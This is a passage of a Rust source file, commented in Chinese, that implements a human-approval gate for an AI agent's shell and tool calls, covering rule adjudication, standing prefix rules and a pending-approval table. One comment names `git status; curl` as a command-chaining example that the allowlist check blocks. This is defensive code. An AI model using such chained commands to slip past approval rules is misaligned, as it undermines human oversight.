                // 调用 service 会死锁；锁作用域均收在语句内）
                let pending = {
                    let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
                    t.adk_pending
                        .iter()
                        .find(|(_, slot)| slot.request.function_call_id.as_deref() == Some(address))
                        .map(|((scope, fp), _)| (scope.clone(), fp.clone()))
                };
                let Some((scope, fingerprint)) = pending else {
                    return Ok(None);
                };
                let t = self.inner.tables.lock().map_err(|_| adk_lock_err())?;
                t.requests
                    .values()
                    .find(|r| r.is_open() && r.scope == scope && r.fingerprint == fingerprint)
                    .cloned()
            }
        };
        let mut current = match found {
            Some(request) => request,
            None => return Ok(None),
        };
        for _ in 0..2 {
            let approver = adk_core::principal::SubjectRef::human(current.scope.user_id.clone());
            let decision = match &action {
                NativeAction::Approve => adk_core::ApprovalDecision::approve(approver),
                NativeAction::Reject { reason } => {
                    adk_core::ApprovalDecision::reject(approver, reason.clone())
                }
                NativeAction::Respond { text } => {
                    adk_core::ApprovalDecision::respond(approver, text.clone())
                }
            };
            match service.decide(&current.id, current.version, decision).await {
                Ok(resolved) => return Ok(Some(resolved)),
                Err(e) if e.code == "approval.version_conflict" => {
                    // 并发变更（部分法定人数/升级步进）：重读重试一次
                    current = match service.get(&current.id).await? {
                        Some(request) if request.is_open() => request,
                        // 已被他方决策落定：幂等成功返回当前形态
                        Some(resolved) => return Ok(Some(resolved)),
                        None => return Err(e),
                    };
                }
                Err(e) if e.code == "approval.already_resolved" => {
                    // 已决幂等：返回当前请求（调用方按窄联动/回执处理）
                    return Ok(service.get(&current.id).await?.or(Some(current)));
                }
                Err(e) => return Err(e),
            }
        }
        // 两次 version_conflict 均未落定（并发决策风暴）——透出最后一次冲突语义
        Err(adk_core::AdkError::new(
            adk_core::ErrorComponent::Agent,
            adk_core::ErrorCategory::Conflict,
            "approval.version_conflict",
            format!(
                "approval request '{}' kept changing; retry the decision",
                current.id
            ),
        ))
    }

    /// 原生收件箱会话视图（GET /api/sessions/{id}/approvals 数据源）。
    ///
    /// 语义对齐 InboxQuery 会话过滤（会话 UUID 全局唯一，直接按 scope.session_id
    /// 匹配等价于 app+user+session 三元）：宽 requests 的 open 请求为主面（call_id
    /// 经 fingerprint 从 adk_pending 反查——原生 ApprovalRequest 不携带 call id），
    /// 窄等待表中未被宽面覆盖的条目并入（submit 失败/未装配服务的兜底形态——
    /// 前端审批卡不因原生面缺席而消失）。created_at 升序。
    pub async fn inbox_by_session(&self, session_id: Uuid) -> AppResult<Vec<InboxItem>> {
        let session_key = session_id.to_string();
        let mut items: Vec<InboxItem> = Vec::new();
        let mut covered_calls: std::collections::HashSet<String> = Default::default();
        // 宽面段（单锁）：open 请求主面（call_id 经 fingerprint 从停靠调用反查——
        // 原生 ApprovalRequest 不携带 call id）。锁不跨 await：窄段查库在锁外。
        {
            let t = self.inner.tables.lock().map_err(|_| lock_err())?;
            for request in t.requests.values() {
                if !request.is_open() || request.scope.session_id != session_key {
                    continue;
                }
                // 同 (scope, fingerprint) 反查停靠调用拿 call_id 与原始参数
                let pending = t
                    .adk_pending
                    .get(&(request.scope.clone(), request.fingerprint.clone()));
                let (call_id, preview) = match pending {
                    Some(slot) => (
                        slot.request.function_call_id.clone().unwrap_or_default(),
                        // L3 修复：宽面 inbox preview 与卡面/窄表统一走脱敏+2048 截断函数
                        tools::gating::redacted_preview(&slot.request.args),
                    ),
                    // 无 pending 条目（已决待 apply 窗口/纯请求形态）：原生自带脱敏参数
                    None => (
                        String::new(),
                        serde_json::to_string(&request.args_redacted).unwrap_or_default(),
                    ),
                };
                if !call_id.is_empty() {
                    covered_calls.insert(call_id.clone());
                }
                items.push(InboxItem {
                    request_id: request.id.clone(),
                    call_id,
                    tool: request.tool_name.clone(),
                    preview,
                    created_at: request.created_at,
                });
            }
        }
        // 窄等待表兜底并入（库读——submit 失败/服务未装配的兜底形态，以及宽面
        // 重启丢失后挂起审批的前端卡兜底；covered_calls 仍为宽面覆盖标记）。
        // **只列未决行**（decision_json IS NULL）：已写决定未消费的行是"回填中"
        // 状态，列出去会让前端恢复再次点亮审批按钮（复活循环）；已决行的终态
        // 由 approval_resolved 落库行/SSE 事件表达。
        let rows = db_entities::approval_pending::Entity::find()
            // 会话 UUID 全局唯一——按 id/会话寻址的读面不再带租户过滤（Task 2.1）
            .filter(db_entities::approval_pending::Column::SessionId.eq(session_id))
            .filter(db_entities::approval_pending::Column::DecisionJson.is_null())
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        for m in rows {
            if !m.function_call_id.is_empty() && !covered_calls.contains(&m.function_call_id) {
                items.push(InboxItem {
                    request_id: m.id.to_string(),
                    call_id: m.function_call_id.clone(),
                    tool: m.tool,
                    preview: m.preview,
                    created_at: m.created_at,
                });
            }
        }
        items.sort_by_key(|item| item.created_at);
        Ok(items)
    }

    /// 计划 4 契约快照点：绑定租户/会话/用户上下文的窄接口视图（与主实例共享
    /// 等待表），供装配层传入 tools::AdkConfirmationBridge / AgentDeps.approvals。
    /// 租户随会话显式带入（Task 2.1 去固化租户：视图的登记租户面 = 参数）。
    pub fn for_session(
        &self,
        tenant_id: Uuid,
        session_id: Uuid,
        user_id: Uuid,
    ) -> Arc<dyn ApprovalStore> {
        Arc::new(SessionScopedStore {
            inner: Arc::clone(&self.inner),
            tenant_id,
            session_id,
            user_id,
        })
    }

    /// 三层管线裁决：① ShellRule → ② 常驻审批规则（指纹失效回到 Ask）→ ③ 沙箱调度 → Ask。
    ///
    /// 规则匹配面 = 参数租户（组织与权限基座 Task 2.1：去固化租户，多租户单实例
    /// 共享等待表与规则表）；per-session/user 的规则收敛在装配层裁决点补（登记
    /// deviations）。无会话上下文入口：团队锚定规则不参与（E 件归属标注 ④——
    /// 缺团队上下文不得让锚定规则 tenant-wide 失配，保守面与 [`Self::adjudicate_for`]
    /// 的「会话缺席 → 锚定规则不命中」同口径）。
    pub async fn adjudicate(&self, tenant_id: Uuid, tool: &str, cmd: &str) -> AppResult<Verdict> {
        self.adjudicate_scoped(tenant_id, None, tool, cmd).await
    }

    /// [`Self::adjudicate`] 的团队上下文形态（E 件归属标注 ④）：`session_team`
    /// 为目标会话归属团队——团队锚定规则仅对该团队会话参与裁决，NULL 锚（租户
    /// 全域规则）行为不变。
    pub async fn adjudicate_scoped(
        &self,
        tenant_id: Uuid,
        session_team: Option<Uuid>,
        tool: &str,
        cmd: &str,
    ) -> AppResult<Verdict> {
        self.adjudicate_scoped_with_cwd(tenant_id, session_team, tool, cmd, None)
            .await
    }

    /// [`Self::adjudicate_scoped`] 带 shell `cwd` 形态：第三层沙箱白名单直判同时
    /// 校验 cwd 在允许工作区根内（与执行层 cwd 拒绝口径一致，不为越界 cwd 直放）。
    pub async fn adjudicate_scoped_with_cwd(
        &self,
        tenant_id: Uuid,
        session_team: Option<Uuid>,
        tool: &str,
        cmd: &str,
        cwd: Option<&str>,
    ) -> AppResult<Verdict> {
        self.adjudicate_scoped_with_cwd_session(tenant_id, session_team, None, tool, cmd, cwd)
            .await
    }

    /// [`Self::adjudicate_scoped_with_cwd`] 的会话感知内部形态（item229 P1
    /// worktree 基座·五注入点之五）：`session_id` 在场时第三层沙箱白名单直判
    /// 按会话 worktree 根集合校验 cwd（cwd=None 缺省落会话 worktree 真根）——
    /// worktree 内 cwd 不再错失白名单直放；会话缺席语义与旧入口一致。
    async fn adjudicate_scoped_with_cwd_session(
        &self,
        tenant_id: Uuid,
        session_team: Option<Uuid>,
        session_id: Option<Uuid>,
        tool: &str,
        cmd: &str,
        cwd: Option<&str>,
    ) -> AppResult<Verdict> {
        if let Some(v) = self.rule_decision(tenant_id, session_team, cmd).await? {
            return Ok(v);
        }
        if let Some(v) = self
            .approval_rule_decision(tenant_id, session_team, tool, cmd)
            .await?
        {
            return Ok(v);
        }
        if sandbox_gate::can_sandbox_with_cwd_session(
            tool,
            cmd,
            cwd,
            session_id.map(|s| s.to_string()).as_deref(),
        ) {
            return Ok(Verdict::Allow);
        }
        Ok(Verdict::Ask)
    }

    /// 绑定租户/会话/用户上下文的三层裁决入口（装配层 shell 工具接线点）。租户
    /// 取自 run 上下文（adk 身份约定 app_name = tenant_id，调用方解析后传入——
    /// 解析失败按非法请求拒绝）；session/user 作为 user 级规则匹配、归属审计与
    /// 团队锚（E 件归属标注 ④：会话行反查 team_id → 团队锚定规则仅本团队会话
    /// 参与）的扩展锚点。会话行缺席 → 无团队上下文，锚定规则不命中（保守面）。
    pub async fn adjudicate_for(
        &self,
        tenant_id: Uuid,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
    ) -> AppResult<Verdict> {
        let policy = self.session_approval_policy(session_id).await;
        self.adjudicate_for_with_policy_and_cwd(
            tenant_id, session_id, user_id, tool, cmd, &policy, None,
        )
        .await
    }

    /// [`Self::adjudicate_for`] 的显式策略入口（包装器已读 `policy` 时传入避免重复查库）。
    ///
    /// 契约口径（always_confirm 安全口径 + 四档审批扩展）：
    /// - 显式 `Deny`（shell_rules / approval_rules）恒拒，任何策略不覆盖——含新增
    ///   `accept_edits` / `full_access` 档（安全优先：档位只放宽未命中规则的默认动作，
    ///   绝不改写显式规则）；
    /// - `always_confirm` 压制显式 Allow 规则（shell_rules Allow / approval_rules 指纹 Allow），
    ///   降级为 `Verdict::Ask` 由调用方走人工审批卡（standing 压制在 Ask 臂完成）；
    /// - `accept_edits` / `full_access` 在裁决层**零特判**（与 auto_approve 同形）：
    ///   Ask 由调用方包装层按档位谓词（`wire::dto::policy_auto_all` /
    ///   `policy_auto_file_writes`）自动放行；full_access 的 shell 沙箱卸除在执行层
    ///   `SandboxShellExecutor::exec_for` 承接，本层照常给出三层裁决结果；
    /// - 非 `always_confirm` 与沙箱白名单（`can_sandbox`）保持 `adjudicate_scoped` 原语义。
    pub async fn adjudicate_for_with_policy(
        &self,
        tenant_id: Uuid,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
        policy: &str,
    ) -> AppResult<Verdict> {
        self.adjudicate_for_with_policy_and_cwd(
            tenant_id, session_id, user_id, tool, cmd, policy, None,
        )
        .await
    }

    /// [`Self::adjudicate_for`] 带 shell `cwd` 形态（cwd 直传第三层沙箱直判）。
    pub async fn adjudicate_for_with_cwd(
        &self,
        tenant_id: Uuid,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
        cwd: Option<&str>,
    ) -> AppResult<Verdict> {
        let policy = self.session_approval_policy(session_id).await;
        self.adjudicate_for_with_policy_and_cwd(
            tenant_id, session_id, user_id, tool, cmd, &policy, cwd,
        )
        .await
    }

    /// 策略 + shell `cwd` 合并入口（两分支语义共存）：先按 `policy` 处理显式 Allow 规则压制，
    /// 第三层沙箱白名单直判走 `can_sandbox_with_cwd`（同时校验 cwd 不越允许工作区根）。
    // 合并期组合参数包装器（policy+cwd 并存），保留原两入口语义故参数合计超限
    #[allow(clippy::too_many_arguments)]
    pub async fn adjudicate_for_with_policy_and_cwd(
        &self,
        tenant_id: Uuid,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
        policy: &str,
        cwd: Option<&str>,
    ) -> AppResult<Verdict> {
        let _ = user_id; // 扩展锚点（同 adjudicate_for）
        let session_team = self.session_team(session_id).await?;
        if policy == "always_confirm" {
            if let Some(v) = self.rule_decision(tenant_id, session_team, cmd).await? {
                return Ok(match v {
                    Verdict::Allow => Verdict::Ask,
                    other => other,
                });
            }
            if let Some(v) = self
                .approval_rule_decision(tenant_id, session_team, tool, cmd)
                .await?
            {
                return Ok(match v {
                    Verdict::Allow => Verdict::Ask,
                    other => other,
                });
            }
        }
        // 会话感知第三层（worktree 基座 P1）：白名单直判按会话 worktree 根集合校验 cwd
        self.adjudicate_scoped_with_cwd_session(
            tenant_id,
            session_team,
            Some(session_id),
            tool,
            cmd,
            cwd,
        )
        .await
    }

    /// 会话行 → 归属团队（团队锚定规则的会话侧匹配面；行缺席 → None）。
    async fn session_team(&self, session_id: Uuid) -> AppResult<Option<Uuid>> {
        Ok(db_entities::sessions::Entity::find_by_id(session_id)
            .one(self.inner.db.conn())
            .await
            .map_err(db_err)?
            .map(|s| s.team_id))
    }

    /// standing 规则判定（P2-4，best-practices §8）：'总是允许此类命令'常驻规则。
    ///
    /// 行形态：fingerprint IS NULL + prefix_digest = sha256(prefix)——与 V1 命令
    /// 回放规则（fingerprint 非 NULL）双语义共存：`approval_rule_decision` 对
    /// NULL fingerprint 只跳过自身（不短路），standing 行在旧三层完全惰性，
    /// Allow 只可能来自本方法，无双路径。
    ///
    /// 匹配：词级前缀（plain words 前 N 词相等，防 `cargo testx` 伪造）；
    /// 含元字符/非 plain token 的命令整体失格（防 `git status; curl` 连带放行）；
    /// digest 写读一致自检防脏行；scope=0 常驻（哨兵 session 零值）跨会话、
    /// scope=1 精确会话；user/tool 归属锁定。
    pub async fn standing_allow(
        &self,
        tenant_id: Uuid,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
    ) -> AppResult<Option<Verdict>> {
        // 词法关：含元字符/非 plain token 的命令整体失格（规则不命中 → 走原 Ask）
        let Some(cmd_words) = plain_shell_words(cmd) else {
            return Ok(None);
        };
        // 团队锚（E 件归属标注 ④）：锚定规则仅本团队会话参与（会话行缺席 → 仅 NULL 锚）
        let session_team = self.session_team(session_id).await?;
        let rows = db_entities::approval_rules::Entity::find()
            .filter(db_entities::approval_rules::Column::TenantId.eq(tenant_id))
            .filter(db_entities::approval_rules::Column::UserId.eq(user_id))
            .filter(db_entities::approval_rules::Column::Enabled.eq(true))
            .filter(team_anchor_condition(
                session_team,
                db_entities::approval_rules::Column::TeamId,
            ))
            .filter(
                sea_orm::Condition::any()
                    .add(db_entities::approval_rules::Column::Scope.eq(0i16))
                    .add(
                        sea_orm::Condition::all()
                            .add(db_entities::approval_rules::Column::Scope.eq(1i16))
                            .add(db_entities::approval_rules::Column::SessionId.eq(session_id)),
                    ),
            )
            .order_by_asc(db_entities::approval_rules::Column::CreatedAt)
            .order_by_asc(db_entities::approval_rules::Column::Id)
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        let now = chrono::Utc::now();
        for r in rows {
            // standing 行形态自检：fingerprint 必须 None（旧指纹行归 V1 管线管）
            if r.fingerprint.is_some() {
                continue;
            }
            // 生效窗口
            if !r.expires_at.is_none_or(|at| at > now) {
                continue;
            }
            // tool 锁定：None=任意工具
            if r.tool.as_ref().is_some_and(|t| t != tool) {
                continue;
            }
            let Some(prefix) = &r.prefix else { continue };
            let Some(digest) = &r.prefix_digest else {
                continue;
            };
            // 写读一致自检：digest == sha256(prefix)，脏行跳过
            let expected = Sha256::digest(prefix.as_bytes()).to_vec();
            if *digest != expected {
                continue;
            }
            // 词级前缀匹配（规则前缀自身也须 plain）
            let Some(rule_words) = plain_shell_words(prefix) else {
                continue;
            };
            if cmd_words.len() < rule_words.len() {
                continue;
            }
            if cmd_words[..rule_words.len()] == rule_words[..] {
                return Ok(Some(Verdict::Allow));
            }
        }
        Ok(None)
    }

    /// 等待项取回（approve remember 落规则的命令事实源，登记项 2）：以后端等待表
    /// 记录为准、不信任前端回传——preview 是登记时的 args JSON（command 字段即
    /// 审批命令）。双寻址对齐端点口径：call_id 优先（by_call 唯一约束），UUID 形态
    /// 回落 request_id 直取。decide 写 decided 不移除行，回填成功后本方法仍可读。
    pub async fn pending_by_address(
        &self,
        approval_id: &str,
    ) -> AppResult<Option<ApprovalRequest>> {
        // 会话/请求 id 全局唯一——按 id 寻址的读面不再带租户过滤（Task 2.1）
        let conn = self.inner.db.conn();
        let row = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::FunctionCallId.eq(approval_id))
            .one(conn)
            .await
            .map_err(db_err)?;
        let row = match row {
            Some(r) => Some(r),
            None => match Uuid::parse_str(approval_id) {
                Ok(rid) => db_entities::approval_pending::Entity::find_by_id(rid)
                    .one(conn)
                    .await
                    .map_err(db_err)?,
                Err(_) => None,
            },
        };
        Ok(row.map(pending_request_of))
    }

    /// remember 落库（approve 端点"记住该规则"，登记项 2 写侧）：以审批命令为前缀
    /// 落 standing 常驻规则行——fingerprint=NULL + prefix_digest=sha256(prefix)，
    /// scope=0 常驻（ZERO_SESSION 哨兵会话），tool/user 归属锁定（对照 standing
    /// approvals 既有行形态）。词法关：含元字符/非 plain token 的命令不可安全前缀化
    /// （前缀白名单不得连带放行规则作者未见过的命令段）→ 不落返回 false——单次
    /// 批准已生效，"记住"仅对可安全前缀化的命令生效。唯一索引冲突（同前缀规则
    /// 已存在）幂等返回 true。
    pub async fn remember_standing_rule(
        &self,
        tenant_id: Uuid,
        user_id: Uuid,
        tool: &str,
        cmd: &str,
    ) -> AppResult<bool> {
        let prefix = cmd.trim();
        if prefix.is_empty() || plain_shell_words(prefix).is_none() {
            return Ok(false);
        }
        self.remember_standing_rule_scoped(tenant_id, user_id, ZERO_SESSION, tool, prefix, 0)
            .await
    }

    /// remember 落库·作用域版（后端联动批 1，cortex 对齐面板——tokens 前缀 +
    /// 作用域两档）：`scope=0` 长期规则（session 传 ZERO_SESSION 哨兵，跨会话
    /// 生效）与 `scope=1` 会话级规则（session 传真实会话 id，仅本会话生效）——
    /// approval_rules 既有 scope/session_id 列与 [`Self::standing_allow`] 的
    /// 查询过滤（scope 0 或 1+session）同源，零迁移零查询面改动。词法关与唯一
    /// 索引幂等语义同 [`Self::remember_standing_rule`]（后者即本方法 scope=0
    /// 薄包装——布尔兼容路径与结构化粒度路径同一落库出口）。
    pub async fn remember_standing_rule_scoped(
        &self,
        tenant_id: Uuid,
        user_id: Uuid,
        session_id: Uuid,
        tool: &str,
        prefix: &str,
        scope: i16,
    ) -> AppResult<bool> {
        let prefix = prefix.trim();
        if prefix.is_empty() || plain_shell_words(prefix).is_none() {
            return Ok(false);
        }
        // 会话级规则的 session 归属防串台：scope=1 时 session_id 必须是真实会话
        //（调用方从等待项行取），scope=0 强制哨兵（跨会话行不挂具体会话）
        let session_id = if scope == 0 { ZERO_SESSION } else { session_id };
        let am = db_entities::approval_rules::ActiveModel {
            id: Set(Uuid::now_v7()),
            tenant_id: Set(tenant_id),
            user_id: Set(user_id),
            scope: Set(scope),
            session_id: Set(session_id),
            tool: Set(Some(tool.to_string())),
            prefix: Set(Some(prefix.to_string())),
            prefix_digest: Set(Some(Sha256::digest(prefix.as_bytes()).to_vec())),
            fingerprint: Set(None),
            // remember 落的是用户/会话级规则（无团队锚语义——E 件归属标注 ④）
            team_id: Set(None),
            enabled: Set(true),
            expires_at: Set(None),
            created_at: Set(chrono::Utc::now()),
        };
        match am.insert(self.inner.db.conn()).await {
            Ok(_) => Ok(true),
            // 幂等：UNIQUE(user_id, scope, session_id, tool, prefix_digest) 冲突 =
            // 等价规则已存在（重复勾选/重复审批），视作已落成
            Err(e) if is_unique_violation(&e) => Ok(true),
            Err(e) => Err(db_err(e)),
        }
    }

    /// ask-answer 端点回填（文本不走 Decision 通道）；false=通道缺失（非运行中
    /// run / 停靠轮 / 重启后通道失联），调用方回落 decide_by_call 库路径把文本经
    /// `Approve { answer }` 落库（等待表持久化批：通道不可持久化，落库闭环）。
    pub async fn submit_ask_answer(&self, request_id: Uuid, answer: String) -> AppResult<bool> {
        let tx = self
            .inner
            .tables
            .lock()
            .map_err(|_| lock_err())?
            .answer_channels
            .remove(&request_id);
        Ok(tx.and_then(|tx| tx.send(answer).ok()).is_some())
    }

    /// 询问型工具的文本等待：对已登记 pending 挂 answer 通道并 await（ask 端点侧
    /// submit_ask_answer 回填）。行存在性走库（落库形态）；通道挂内存（guard 不跨
    /// await——先取通道再挂起）；已挂 waiter 拒绝二挂。
    pub async fn wait_answer(&self, request_id: Uuid) -> AppResult<String> {
        let exists = db_entities::approval_pending::Entity::find_by_id(request_id)
            .one(self.inner.db.conn())
            .await
            .map_err(db_err)?
            .is_some();
        if !exists {
            return Err(AppError::NotFound);
        }
        let rx = {
            let mut t = self.inner.tables.lock().map_err(|_| lock_err())?;
            match t.answer_channels.get(&request_id) {
                Some(_) => return Err(AppError::NotFound),
                None => {
                    let (tx, rx) = tokio::sync::oneshot::channel();
                    t.answer_channels.insert(request_id, tx);
                    rx
                }
            }
        };
        rx.await
            .map_err(|_| AppError::Internal("Ask answer channel closed".into()))
    }

    /// 第一层：shell_rules（priority 升序第一条命中即裁决）。Allow 命中附加元字符
    /// 防线：pattern 之外的尾巴含 shell 元字符（命令拼接/替换/重定向，见
    /// has_shell_metachar）→ 降级 Ask 交人工——前缀白名单不得连带放行规则外的
    /// 第二段命令；纯参数尾巴才 Allow。deny/ask 命中方向保守无需检查。
    /// 团队锚（E 件归属标注 ④）：NULL 锚规则恒参与；锚定规则仅 `session_team`
    /// 同团队会话参与（None = 无会话上下文 → 仅 NULL 锚参与）。
    async fn shell_rule_decision(
        &self,
        tenant_id: Uuid,
        session_team: Option<Uuid>,
        cmd: &str,
    ) -> AppResult<Option<Verdict>> {
        self.shell_rule_query(tenant_id, session_team, cmd, false)
            .await
    }

    /// 规则匹配分流（L1 修复）：shell 命令走 `shell_rule_decision` 裸前缀匹配；
    /// 非 shell 门控命名空间主体（`mcp+tool:`/`subagent+tool:`/`file+write:`）只走带
    /// 命名空间与 `:` 边界校验的 `namespace_rule_decision`，杜绝 `pattern="m"`/`"f"`
    /// 等短 shell 规则跨域误命中。
    async fn rule_decision(
        &self,
        tenant_id: Uuid,
        session_team: Option<Uuid>,
        cmd: &str,
    ) -> AppResult<Option<Verdict>> {
        if tools::gating::namespace_of_subject(cmd).is_some() {
            self.shell_rule_query(tenant_id, session_team, cmd, true)
                .await
        } else {
            self.shell_rule_decision(tenant_id, session_team, cmd).await
        }
    }

    /// `shell_rules` 查询共用实现：`namespaced_only=false` 为 shell 原语义；`true` 时
    /// 仅接受显式以 `"{ns}:"` 开头且收口在域边界（`"{ns}:"` 本身）或完整工具名边界
    /// （`"{ns}:{tool}:"` 或其后更长的参数前缀，tool 段非空不含 `{`）的规则 pattern。
    async fn shell_rule_query(
        &self,
        tenant_id: Uuid,
        session_team: Option<Uuid>,
        cmd: &str,
        namespaced_only: bool,
    ) -> AppResult<Option<Verdict>> {
        let ns_prefix = tools::gating::namespace_of_subject(cmd).map(|ns| format!("{ns}:"));
        let rows = db_entities::shell_rules::Entity::find()
            .filter(db_entities::shell_rules::Column::TenantId.eq(tenant_id))
            .filter(db_entities::shell_rules::Column::Enabled.eq(true))
            .filter(team_anchor_condition(
                session_team,
                db_entities::shell_rules::Column::TeamId,
            ))
            .order_by_asc(db_entities::shell_rules::Column::Priority)
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        for r in rows {
            if namespaced_only {
                let Some(prefix) = &ns_prefix else { continue };
                let Some(rest_pattern) = r.pattern.strip_prefix(prefix.as_str()) else {
                    continue;
                };
                // 边界校验：rest_pattern 为空 = 域级规则（"{ns}:"）；否则必须在 tool 名后
                // 紧跟 `:`（拒绝 `mcp+tool:mcp__fs` 半截工具名匹配更长工具名）。
                let boundary_ok = if rest_pattern.is_empty() {
                    true
                } else {
                    rest_pattern.split_once(':').is_some_and(|(tool_part, _)| {
                        !tool_part.is_empty()
                            && !tool_part.contains('{')
                            && !tool_part.contains('"')
                    })
                };
                if !boundary_ok {
                    continue;
                }
            }
            let Some(rest) = cmd.strip_prefix(r.pattern.as_str()) else {
                continue;
            };
            return Ok(Some(match r.action {
                ACTION_ALLOW if has_shell_metachar(rest) => Verdict::Ask,
                ACTION_ALLOW => Verdict::Allow,
                // 模型可见 Deny reason 英文口径（登记项 5）：reason 经工具层拒绝
                // 文案格式化后回填进模型上下文
                ACTION_DENY => Verdict::Deny(format!("Denied by shell rule: {}", r.pattern)),
                ACTION_ASK => Verdict::Ask,
                _ => Verdict::Ask,
            }));
        }
        Ok(None)
    }

    /// 第二层：会话审批策略（常驻规则 + 指纹失效）。tool+prefix 命中且 fingerprint
    /// 匹配才 Allow；指纹缺失/不符=失效 → 规则自身跳过（兜底 Ask 由管线末层给出），
    /// 不短路屏蔽后面的指纹 Allow 规则。遍历按 (created_at, id) 固定升序——DB 无序
    /// 返回会令同前缀多规则的命中次序漂移（作废与批准后写回新指纹由 approve 回填
    /// 路径落库，V1 本层只做判定）。团队锚口径同 [`Self::shell_rule_decision`]。
    async fn approval_rule_decision(
        &self,
        tenant_id: Uuid,
        session_team: Option<Uuid>,
        tool: &str,
        cmd: &str,
    ) -> AppResult<Option<Verdict>> {
        let rows = db_entities::approval_rules::Entity::find()
            .filter(db_entities::approval_rules::Column::TenantId.eq(tenant_id))
            .filter(db_entities::approval_rules::Column::Enabled.eq(true))
            .filter(team_anchor_condition(
                session_team,
                db_entities::approval_rules::Column::TeamId,
            ))
            .order_by_asc(db_entities::approval_rules::Column::CreatedAt)
            .order_by_asc(db_entities::approval_rules::Column::Id)
            .all(self.inner.db.conn())
            .await
            .map_err(db_err)?;
        let now = chrono::Utc::now();
        for r in rows {
            // 生效窗口：expires_at 未过期
            if !r.expires_at.is_none_or(|at| at > now) {
                continue;
            }
            // tool 锁定：None=任意工具
            if r.tool.as_ref().is_some_and(|t| t != tool) {
                continue;
            }
            let Some(prefix) = &r.prefix else { continue };
            if !cmd.starts_with(prefix.as_str()) {
                continue;
            }
            let Some(recorded) = &r.fingerprint else {
                // 无指纹的常驻规则视为"曾经批准过该前缀"——指纹缺失按失效处理，
                // 只作用于自身跳过，不得短路返回（否则会屏蔽后面的指纹 Allow 规则）
                continue;
            };
            if recorded == &fingerprint_of(cmd) {
                return Ok(Some(Verdict::Allow));
            }
        }
        Ok(None)
    }
}

/// 三档策略门接口（`tools::gating::PolicyGate`）：MCP/子代理/文件写审批包装层经此
/// 复用本实例既有 `session_approval_policy` + `adjudicate_for_with_policy` 单源裁决，
/// 零规则模型新增。`approval_store` 返回自身 clone（共享同一 `Arc<Inner>`）。
#[async_trait::async_trait]
impl tools::gating::PolicyGate for ApprovalGateImpl {
    async fn session_policy(&self, session_id: Uuid) -> String {
        self.session_approval_policy(session_id).await
    }

    async fn adjudicate_for_policy(
        &self,
        tenant_id: Uuid,
        session_id: Uuid,
        user_id: Uuid,
        tool: &str,
        subject: &str,
        policy: &str,
    ) -> AppResult<tools::gating::PolicyVerdict> {
        self.adjudicate_for_with_policy(tenant_id, session_id, user_id, tool, subject, policy)
            .await
            .map(|v| match v {
                Verdict::Allow => tools::gating::PolicyVerdict::Allow,
                Verdict::Deny(reason) => tools::gating::PolicyVerdict::Deny(reason),
                Verdict::Ask => tools::gating::PolicyVerdict::Ask,
            })
    }

    fn approval_store(&self) -> Arc<dyn ApprovalStore> {
        Arc::new(self.clone())
    }
}

/// 契约 C 窄接口：record_pending 登记（等待表落库 + function_call_id 唯一约束，
/// upsert 幂等）、list_pending 列举、take_decision 审批桥/工具重入取回填、decide
/// REST 回填、pending_count 计数、cancel_pending 生命周期清理（供
/// tools::AdkConfirmationBridge 消费，装进 AgentDeps.approvals）。
///
/// 等待表持久化批：全方法走 `approval_pending` 表（重启恢复面——REST 回填与工具
/// 重入对重启前登记的 pending 仍生效）。回填为单行条件 UPDATE（CAS 写决定
/// `WHERE decision_json IS NULL`，已决幂等 false）；取决定为单行条件 DELETE
/// （`WHERE decision_json IS NOT NULL`，取走即消费删行、二次 None 幂等）——行级
/// 原子防重复消费。
///
/// 无超时（审批挂起语义，`docs/approval-timeout-semantics.md`）：未决行一直存活
/// 到用户决定被 take 消费，或 run 收尾/显式 cancel_pending 清理——不因时长自动
/// 拒绝。`adk_core::RunConfig` 的 `approval_store` + 默认
/// `deny_on_confirmation_timeout=false` 让框架侧确认等待超时后同样转 held
/// （spec 3.3 §7.3），与本表语义一致。

#[async_trait::async_trait]
impl ApprovalStore for ApprovalGateImpl {
    fn policy_gate(&self) -> Option<Arc<dyn tools::gating::PolicyGate>> {
        Some(Arc::new(self.clone()))
    }

    async fn record_pending(&self, req: ApprovalRequest) -> AppResult<()> {
        let conn = self.inner.db.conn();
        let existing = db_entities::approval_pending::Entity::find_by_id(req.request_id)
            .one(conn)
            .await
            .map_err(db_err)?;
        if existing.is_none() {
            // 容量上限（租户面 COUNT，超容拒绝——防无界等待表）；同 request_id
            // 重登记不占新容量（替换语义）
            let count = db_entities::approval_pending::Entity::find()
                .filter(db_entities::approval_pending::Column::TenantId.eq(req.tenant_id))
                .count(conn)
                .await
                .map_err(db_err)?;
            if count >= WAITING_CAP as u64 {
                // 模型可见文案英文口径（登记项 5）：本 Err 经确认桥回填进模型上下文
                return Err(AppError::Invalid(format!(
                    "Approval waiting table full (cap {WAITING_CAP}); registration rejected"
                )));
            }
        }
        // 已决条目保留（C2③）：同 (tenant, call_id) 的行已写决定（用户已回填、桥/
        // 工具尚未 take 走）时，同 call_id 的新登记直接放弃——resume 重入/桥重试
        // 场景的 upsert 不得物理删除已回填未消费的决定（早到回填丢失缺陷）
        let decided = db_entities::approval_pending::Entity::find()
            .filter(db_entities::approval_pending::Column::TenantId.eq(req.tenant_id))
            .filter(
                db_entities::approval_pending::Column::FunctionCallId
                    .eq(req.function_call_id.as_str()),
            )
            .filter(db_entities::approval_pending::Column::DecisionJson.is_not_null())
            .one(conn)
            .await
            .map_err(db_err)?;
        if decided.is_some() {
            return Ok(());
        }
        // upsert 幂等：同 (tenant_id, call_id) 重登记先清旧行（request_id 变化时旧
        // 行被新行取代，桥重试/恢复场景不产生第二条；已决旧行已被上方保留分支拦截，
        // 此处清掉的只剩未决行）。同 call_id 旧行的 ask 文本通道随行清场（sender
        // drop → waiter 收 Closed）。清理与写行为两条独立语句（删后写前的崩溃窗口
        // 只丢单条挂起项，量级同进程重启面，前端 4101 幂等兜底——不加事务的简单
        // 正确优先，审批低频路径）。
        let replaced = db_entities::approval_pending::Entity::find()
